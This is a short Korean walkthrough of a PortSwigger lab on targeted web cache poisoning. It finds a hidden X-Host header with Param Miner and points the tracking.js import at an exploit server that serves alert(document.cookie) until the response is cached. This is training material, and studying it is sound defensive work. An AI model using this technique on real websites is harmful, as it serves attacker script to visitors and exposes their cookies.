# 알 수 없는 헤더를 이용한 표적 웹 캐시 포이즈닝

- 원문: [Lab](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-targeted-using-an-unknown-header)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

알 수 없는(비공개) unkeyed 헤더를 찾아 표적 오염.

## 풀이

Param Miner로 숨은 입력 헤더 `X-Host`를 찾는다. 이 값이 JS import의 절대 URL 생성에 쓰인다.

1. 홈 `GET /` 요청에 Param Miner "Guess headers" → `X-Host` 헤더 발견.
2. Repeater로 보내 cache-buster 추가 후 `X-Host: example.com`을 넣으면, `/resources/js/tracking.js`를 불러오는 URL이 이 값으로 동적 생성됨을 확인.
3. 익스플로잇 서버 파일명을 `/resources/js/tracking.js`로, body에 `alert(document.cookie)`를 넣어 저장.
4. 요청에 `X-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net`을 넣고, 내 익스플로잇 URL이 반영 + `X-Cache: hit`가 될 때까지 전송.
5. cache-buster 제거 후 재전송으로 정식 캐시 오염.

## 포인트

- 특정 사용자군을 겨냥한 캐시 오염: 숨은 헤더(`X-Host`)가 리소스 URL 생성에 쓰이면, 그 import를 공격자 서버로 돌려 XSS.
